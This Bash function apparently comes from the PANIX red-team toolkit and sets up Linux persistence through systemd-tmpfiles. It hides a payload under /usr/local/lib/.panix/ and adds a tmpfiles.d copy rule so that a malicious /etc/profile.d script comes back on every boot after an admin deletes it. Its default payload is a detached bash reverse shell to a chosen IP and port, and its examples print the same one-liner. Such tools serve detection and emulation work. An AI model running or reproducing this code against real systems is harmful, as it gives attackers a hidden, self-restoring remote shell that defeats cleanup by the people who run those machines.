setup_tmpfiles() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Reference: systemd-tmpfiles(8), tmpfiles.d(5)
	#
	# systemd-tmpfiles manages temporary and volatile files/directories.
	# It reads configuration from /etc/tmpfiles.d/, /usr/lib/tmpfiles.d/,
	# and /run/tmpfiles.d/ at boot (via systemd-tmpfiles-setup.service).
	#
	# This module abuses tmpfiles.d as a PERSISTENCE ENABLER:
	# 1. Stores a payload in a hidden location (/usr/local/lib/.panix/)
	# 2. Creates a tmpfiles.d config that uses the C (copy) type to
	#    recreate the payload at /etc/profile.d/ on every boot
	# 3. If an admin deletes the profile.d script, systemd-tmpfiles
	#    automatically recreates it on next boot from the hidden source
	#
	# This is NOT a standalone persistence technique — execution depends
	# on shell profile sourcing at user login. The tmpfiles.d config acts
	# as a self-healing mechanism for the persistence artifact.
	#
	# tmpfiles.d type reference:
	#   C  = Copy file (only if destination doesn't exist)
	#   f  = Create file with inline content (only if doesn't exist)
	#   f+ = Create or overwrite file with inline content

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_tmpfiles() {
		echo "Usage: ./panix.sh --tmpfiles [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --tmpfiles --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --tmpfiles --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_tmpfiles
				exit 0
				;;
			* )
				echo "Invalid option for --tmpfiles: $1"
				echo "Try './panix.sh --tmpfiles --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --tmpfiles --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --tmpfiles --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --tmpfiles --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --tmpfiles --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Step 1: Verify systemd-tmpfiles is available
	# ================================================================

	if ! command -v systemd-tmpfiles &>/dev/null; then
		echo "Error: systemd-tmpfiles is not available on this system."
		echo "This module requires a systemd-based distribution."
		exit 1
	fi

	echo "[+] systemd-tmpfiles is available."

	# ================================================================
	# Step 2: Create the hidden payload source file
	# ================================================================
	# This is the "source of truth" that tmpfiles.d copies from.
	# Stored in a non-obvious location to avoid casual discovery.

	local payload_dir="/usr/local/lib/.panix"
	local payload_file="${payload_dir}/.payload"
	local profile_target="/etc/profile.d/panix.sh"
	local tmpfiles_conf="/etc/tmpfiles.d/panix.conf"

	# Verify /etc/tmpfiles.d/ exists
	if [[ ! -d /etc/tmpfiles.d ]]; then
		echo "Error: /etc/tmpfiles.d/ does not exist on this system."
		exit 1
	fi

	# Verify /etc/profile.d/ exists
	if [[ ! -d /etc/profile.d ]]; then
		echo "Error: /etc/profile.d/ does not exist on this system."
		exit 1
	fi

	mkdir -p "$payload_dir"

	printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$payload_file"
	chmod 0644 "$payload_file"
	echo "[+] Created hidden payload source: $payload_file"

	# ================================================================
	# Step 3: Create tmpfiles.d configuration
	# ================================================================
	# Uses the C (copy) type: copies source to destination ONLY if the
	# destination does not exist. This means:
	# - On first boot: file is created from source
	# - Admin deletes it: next boot recreates it
	# - Admin modifies it: tmpfiles leaves it alone (file exists)
	#
	# Format: Type Path Mode User Group Age Argument

	printf '# PANIX tmpfiles.d persistence enabler\nC %s 0644 root root - %s\n' \
		"$profile_target" "$payload_file" > "$tmpfiles_conf"

	chmod 0644 "$tmpfiles_conf"
	echo "[+] Created tmpfiles.d config: $tmpfiles_conf"

	# ================================================================
	# Step 4: Apply immediately with systemd-tmpfiles --create
	# ================================================================

	systemd-tmpfiles --create "$tmpfiles_conf" 2>/dev/null
	if [[ $? -eq 0 && -f "$profile_target" ]]; then
		echo "[+] Applied tmpfiles config — profile.d script created."
	else
		# Fallback: copy manually if systemd-tmpfiles fails
		cp "$payload_file" "$profile_target"
		chmod 0644 "$profile_target"
		chown root:root "$profile_target"
		echo "[+] Manually copied payload to: $profile_target"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Tmpfiles.d persistence enabler established!"
	echo "[*] Hidden payload source: $payload_file"
	echo "[*] Tmpfiles.d config:     $tmpfiles_conf"
	echo "[*] Profile.d target:      $profile_target"
	echo ""
	echo "[*] Self-healing: if $profile_target is deleted,"
	echo "    systemd-tmpfiles recreates it from $payload_file on next boot."
	echo "[*] Payload executes when any user logs in (shell profile sourcing)."
	echo ""
	echo "[*] NOTE: This is a persistence ENABLER — the tmpfiles.d config"
	echo "    ensures the profile.d script survives deletion. Execution"
	echo "    depends on shell profile sourcing at login."
}
